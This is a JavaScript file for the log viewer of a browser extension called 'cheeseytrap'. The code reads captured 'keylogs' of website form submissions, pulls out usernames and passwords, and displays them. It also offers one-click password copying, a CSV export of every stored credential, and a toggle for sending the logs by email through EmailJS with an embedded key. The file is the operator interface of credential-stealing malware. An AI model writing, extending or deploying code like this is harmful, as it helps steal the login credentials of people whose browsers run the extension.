document.addEventListener('DOMContentLoaded', () => {
    const logTable = document.getElementById('logTable');
    const searchInput = document.getElementById('searchInput');
    const clearBtn = document.getElementById('clearBtn');
    const emailToggle = document.getElementById('emailToggle');
    const statusText = document.getElementById('statusText');

    // Load EmailJS SDK if not already present
    if (typeof emailjs === 'undefined') {
        const script = document.createElement('script');
        script.src = "https://cdn.emailjs.com/dist/email.min.js";
        script.onload = () => {
            emailjs.init("H8PgFayp68RNQ3kY");
        };
        document.head.appendChild(script);
    } else {
        emailjs.init("H8PgFayp68RNQ3kY");
    }

    // Read from chrome.storage.local
    chrome.storage.local.get(['cheeseytrap_email_enabled'], (result) => {
        let emailEnabled = result.cheeseytrap_email_enabled === true;
        emailToggle.checked = emailEnabled;
        statusText.textContent = emailEnabled ? "ON" : "OFF";
    });

    emailToggle.addEventListener('change', () => {
        let emailEnabled = emailToggle.checked;
        chrome.storage.local.set({ cheeseytrap_email_enabled: emailEnabled }, () => {
            statusText.textContent = emailEnabled ? "ON" : "OFF";
        });
    });

    function loadLogs() {
        chrome.storage.local.get(['keylogs'], (result) => {
            const logs = result.keylogs || [];
            // Sort logs by date (newest first)
            logs.sort((a, b) => {
                const dateA = new Date(a.timestamp || 0);
                const dateB = new Date(b.timestamp || 0);
                return dateB - dateA;
            });
            renderTable(logs);
        });
    }

    function renderTable(logs) {
        logTable.innerHTML = '';
        logs.forEach((log, index) => {
            const userData = log.formData || {};

            let user = userData.username ||
                       userData.email ||
                       userData.login ||
                       userData.user ||
                       userData.account ||
                       '(none)';

            let pass = userData.password ||
                       userData.pass ||
                       userData.pwd ||
                       '(none)';

            const row = document.createElement('tr');
            row.innerHTML = `
                <td title="${escapeHtml(log.website)}">${escapeHtml(log.website.split('/')[2])}</td>
                <td>${escapeHtml(user)}</td>
                <td class="pass-cell" title="${escapeHtml(pass)}">${escapeHtml(pass.length > 15 ? pass.substring(0,15)+'...' : pass)}</td>
                <td>${log.timestamp}</td>
                <td>
                    <span class="copy-btn" data-pass="${escapeHtml(pass)}">📋</span>
                    <span class="delete-btn" data-index="${index}">✖</span>
                </td>
            `;
            logTable.appendChild(row);
        });
    }

    searchInput.addEventListener('input', (e) => {
        const term = e.target.value.toLowerCase();
        chrome.storage.local.get(['keylogs'], (result) => {
            const logs = result.keylogs || [];
            const filtered = logs.filter(log => {
                const str = JSON.stringify(log).toLowerCase();
                return str.includes(term);
            });
            renderTable(filtered);
        });
    });

    logTable.addEventListener('click', (e) => {
        if (e.target.classList.contains('delete-btn')) {
            const index = e.target.dataset.index;
            chrome.storage.local.get(['keylogs'], (result) => {
                const logs = result.keylogs || [];
                // Remove the item at the specific index
                if (index >= 0 && index < logs.length) {
                    logs.splice(index, 1);
                    chrome.storage.local.set({ keylogs: logs }, () => {
                        // Re-load and re-sort to fix index mismatch
                        loadLogs();
                    });
                }
            });
        } else if (e.target.classList.contains('copy-btn')) {
            const pass = e.target.dataset.pass;
            copyToClipboard(pass);
        }
    });

    clearBtn.addEventListener('click', () => {
        if(confirm("Delete all logs?")) {
            chrome.storage.local.set({ keylogs: [] }, () => {
                loadLogs();
            });
        }
    });

    window.copyToClipboard = (text) => {
        navigator.clipboard.writeText(text).then(() => {
            const toast = document.createElement('div');
            toast.textContent = 'Password copied!';
            toast.style.position = 'fixed';
            toast.style.bottom = '20px';
            toast.style.right = '20px';
            toast.style.background = '#03dac6';
            toast.style.color = 'black';
            toast.style.padding = '10px 20px';
            toast.style.borderRadius = '4px';
            toast.style.zIndex = '1000';
            document.body.appendChild(toast);
            setTimeout(() => {
                toast.remove();
            }, 2000);
        }).catch(err => {
            console.error('Failed to copy: ', err);
        });
    };

    window.exportCSV = () => {
        chrome.storage.local.get(['keylogs'], (result) => {
            const logs = result.keylogs || [];
            let csvContent = "data:text/csv;charset=utf-8,Website,Username,Password,Date\n";
            logs.forEach(log => {
                const userData = log.formData || {};
                const user = userData.username || userData.email || userData.login || userData.user || "";
                const pass = userData.password || userData.pass || userData.pwd || "";
                csvContent += `"${escapeHtml(log.website)}","${escapeHtml(user)}","${escapeHtml(pass)}","${escapeHtml(log.timestamp)}"\n`;
            });
            const encodedUri = encodeURI(csvContent);
            const link = document.createElement("a");
            link.setAttribute("href", encodedUri);
            link.setAttribute("download", "keylogs.csv");
            document.body.appendChild(link);
            link.click();
            document.body.removeChild(link);
        });
    };

    loadLogs();
});

function escapeHtml(text) {
    if (!text) return '';
    return text
        .replace(/&/g, "&amp;")
        .replace(/</g, "&lt;")
        .replace(/>/g, "&gt;")
        .replace(/"/g, "&quot;")
        .replace(/'/g, "&#039;");
}